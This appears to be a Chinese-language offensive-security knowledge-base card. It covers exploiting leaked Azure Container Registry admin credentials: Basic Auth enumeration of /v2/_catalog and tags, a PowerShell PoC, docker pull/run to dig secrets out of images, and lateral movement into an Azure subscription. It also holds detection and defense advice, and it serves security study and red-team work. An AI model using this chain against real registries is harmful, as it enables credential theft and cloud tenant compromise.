---
id: cloud-container-azure-acr-admin-credential-registry-enum-image-secret
title: Azure Container Registry 管理员凭据泄露：Basic Auth 直连 /v2/_catalog 与 tags/list 枚举、docker pull/run 翻镜像内密钥，进而横向 Azure 订阅
type: scenario
domain: cloud
path: cloud/container
technique: azure-acr-admin-credential-registry-enum-image-secret-loot
tags:
- cloud
- azure
- container
- acr
- registry
- docker
- credential-leak
- image
- information-disclosure
- privilege-escalation
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-22'
updated: '2026-11-22'
verification:
  verified_by: verifier-V1008
  verified_at: '2026-11-22T22:52:06+08:00'
  notes: 已对照原文与4张图核对：ACR Admin user 控制台（图01）、Get-AzPasswords 转储 ACR-AdminUser 凭据（图02）、PowerShell Basic Auth 请求 /v2/_catalog（图03）与 /v2/<image>/tags/list 生成 docker pull 清单（图04）均与卡中 PoC 一致；docker login/pull/run 翻镜像取存储密钥/Key Vault/服务主体凭据的链条与原文一致；az acr list/repository list/show-tags 路径与原文一致。原文为译文，卡内未含作者/原文地址/URL/source 字段。原文无版本信息，未设 affected_versions 正确。dedup 最高相关为 cloud-container-docker-registry-v2-unauth-catalog-image-secret-dump（cosine 0.8939），后者是自建 distribution 未授权访问，本卡是 ACR Admin 凭据泄露+Basic Auth+Azure 订阅横向，触发前提与后续链不同，非同一链，保留。未实机复现；图片01/02中用户名、ACR 名为原文示例值 netspiACR，仅作命令示例未含来源归属。
url: /docs/cloud/container/cloud-container-azure-acr-admin-credential-registry-enum-image-secret/
draft: false
kb_aliases:
- ACR 管理员账户凭据泄露
- azurecr.io docker login
- /v2/_catalog Basic Auth
- Get-AzACR MicroBurst
- Get-AzPasswords 转储 ACR 凭据
- 镜像内 Azure 凭据
- ACR Reader 读全部镜像
---

## 一句话结论

拿到 Azure 容器注册表（ACR）管理员账户（Admin user）的用户名/密码后，除了 `docker login`，还可以直接用 HTTP Basic 认证调用 Docker Registry v2 API：`https://<acr>.azurecr.io/v2/_catalog` 枚举全部仓库、`/v2/<image>/tags/list` 枚举 tag，`docker pull` 后在本地 `docker run -it --entrypoint /bin/bash` 翻镜像文件，常能在镜像里挖到 Azure 存储账户密钥、Key Vault 或服务主体凭据，从而从「一个 ACR 凭据」扩展到整个 Azure 订阅；如果已有 Azure CLI 会话，`az acr list` / `az acr repository list` / `show-tags` 更直接，而且 ACR 的读权限（Reader）就能列出并拉取全部镜像，往往比预期权限更大。

## 原理

- **ACR 的两种认证**：Azure AD 单次登录（`az acr login`）或 ACR 管理员账户（Admin user，控制台默认关闭）。Admin user 开启后就是一个固定的用户名/密码，可用 Docker/Basic Auth 直接认证；这类凭据常因误传到 GitHub、Jenkins、公开存储（原文真实案例是公开的 Azure 存储里放了含 ACR 凭据的 Terraform 脚本）或 `Get-AzPasswords` 之类工具从订阅批量转储而泄露。
- **Registry v2 API 不绑定 Azure AD**：`/v2/_catalog` 列出仓库名，`/v2/<name>/tags/list` 列出 tag；认证就是 HTTP `Authorization: Basic Base64(USER:PASS)`。因此只有一组 ACR 凭据、没有 Azure 会话时，也能用 PowerShell/curl 完成枚举。
- **镜像即文件系统**：`docker pull` 拉下的镜像各层叠加就是容器 rootfs，配置文件、脚本、证书、密钥（`.npmrc`、`.env`、应用配置、云凭据文件）都在其中；用 `docker run -it --entrypoint /bin/bash <image>:<tag>` 进入交互 shell 即可逐个翻查。
- **危害升级路径**：镜像里打包的 Azure 存储账户密钥、Key Vault 名称/访问凭据、服务主体 secret 可直接用于订阅内横向；原文真实案例即从 ACR 镜像中取得存储密钥、Key Vault 与其它服务主体凭据。
- **Azure CLI 路径与权限边界**：已登录 Azure CLI 且有 ACR 读权限时，`az acr list` 找注册表、`az acr repository list --name <acr>` 列仓库、`az acr repository show-tags --name <acr> --repository <repo>` 列 tag，再 `docker login <acr>.azurecr.io`。注意 ACR 的读权限足以列出和提取任意镜像，可能比管理员以为的权限大。
- **工具**：MicroBurst 的 `Get-AzACR` 把上述 Basic Auth 枚举封装成一条命令并直接输出 `docker pull` 列表（`-all` 输出所有 tag）；`Get-AzPasswords` 可从 Azure 订阅中转储 ACR 管理员账户凭据。

## 触发条件

- 已获得 ACR Admin user 的用户名/密码（以及 login server，如 `exampleacr.azurecr.io`），或已有可读该 ACR 的 Azure 会话。
- ACR 网络可达（公共端点，或攻击者位于其允许网络/私有端点内）。
- ACR 中确实存在镜像，且镜像中打包了敏感配置/密钥，或镜像本身能提供下一步凭据。
- 若只用 Admin user：该账户需处于开启状态（部分组织默认关闭）。

## 利用步骤

1. 直接尝试登录：`docker login -u USER_NAME -p PASSWORD EXAMPLEACR.azurecr.io`。
2. 无 Azure CLI 时用 Registry v2 API 枚举（Basic Auth）：
   - `GET https://EXAMPLEACR.azurecr.io/v2/_catalog` 取 `repositories` 列表；
   - 对每个仓库 `GET https://EXAMPLEACR.azurecr.io/v2/<IMAGE_NAME>/tags/list` 取 tag。
   - 或使用 `Get-AzACR -username <u> -password <p> -registry <acr>.azurecr.io [-all]` 输出 `docker pull` 清单。
3. 按清单拉取镜像：`docker pull EXAMPLEACR.azurecr.io/<repo>:<tag>`（注意磁盘空间）。
4. 启动交互 shell 翻文件：`docker run -it --entrypoint /bin/bash EXAMPLEACR.azurecr.io/<repo>:<tag>`，重点看应用配置、CI 脚本、云凭据文件、证书与历史层。
5. 用镜像中找到的存储密钥/Key Vault/服务主体凭据继续横向 Azure 订阅。
6. Azure CLI 替代路径：`az acr list` → `az acr repository list --name <acr>` → `az acr repository show-tags --name <acr> --repository <repo>` → `docker login` → pull。

## PoC

```powershell
# Basic Auth 枚举 _catalog 与各仓库 tags（原文 PowerShell 封装的核心）
$credential = "${username}:${password}"
$base64 = [System.Convert]::ToBase64String([System.Text.Encoding]::ASCII.GetBytes($credential))
$headers = @{ Authorization = "Basic $base64" }
$images = ((Invoke-WebRequest -Uri (-join('https://',$registry,'/v2/_catalog')) -Headers $headers).content | ConvertFrom-Json)
$images.repositories | ForEach-Object {
  $tags = ((Invoke-WebRequest -Uri (-join('https://',$registry,'/v2/',$_,'/tags/list')) -Headers $headers).content | ConvertFrom-Json)
  if($all){ForEach ($tag in $tags.tags){Write-Host "docker pull"$registry"/"$_":"$tag}}
  else{Write-Host (-join('docker pull ',$registry,'/',$_ ,':',($tags.tags[0])))}
}
```

```bash
docker login -u USER_NAME -p PASSWORD EXAMPLEACR.azurecr.io
docker pull EXAMPLEACR.azurecr.io/dockercore:1234
docker run -it --entrypoint /bin/bash EXAMPLEACR.azurecr.io/dockercore:1234
```

```text
# Azure CLI 路径
az acr list
az acr repository list --name netspiACR
az acr repository show-tags --name netspiACR --repository ACRtestImage
docker login EXAMPLEACR.azurecr.io
```

## 变体与关联

- 与 `cloud-container-docker-registry-v2-unauth-catalog-image-secret-dump` 对比：同样走 Registry v2 `/v2/_catalog` + pull + 镜像内取密钥，但那张卡是 registry 完全未授权；本卡是 ACR 的 Admin user 凭据泄露场景，认证方式是 Basic Auth（或 Azure AD），后续扩展到 Azure 订阅（存储密钥/Key Vault/服务主体）。
- 与 `cloud-container-image-config-history-secret-leak` 对比：那张卡从 OCI config/history 元数据读构建期凭据、无需拉层；本卡是拉取并运行镜像翻层内文件，二者可组合（先 `crane config`，再 pull/run）。
- 变体：仅用 Azure CLI（Azure AD 身份）枚举；用 `Get-AzPasswords` 从订阅批量收集 ACR 管理员凭据；对私有端点/网络受限 ACR 需先进入允许网络。
- 边界：Admin user 未开启、ACR 仅私有端点且不可达、账号无 pull 权限、镜像中无敏感信息时链不成立；ACR 权限模型需注意 Reader 已能读全部镜像。

## 检测与防御

- 检测：Registry 访问日志中出现携带 Basic 认证的 `/v2/_catalog`、`/v2/<repo>/tags/list` 批量枚举与集中 `docker pull`；来自异常 IP/非 CI 来源的 ACR 登录；订阅中 Admin user 被开启（`adminUserEnabled=true`）；代码/CI/公开存储中出现 ACR 凭据（secret scanning）。
- 防御：保持 Admin user 默认关闭，优先使用 Azure AD + RBAC 最小权限；高级 SKU 使用私有端点/网络规则限制来源；定期轮换凭据；不要把密钥/凭据打进镜像（使用 Key Vault/托管身份），CI 中启用密钥扫描；按订阅/环境隔离 ACR 与 Key Vault 访问策略。
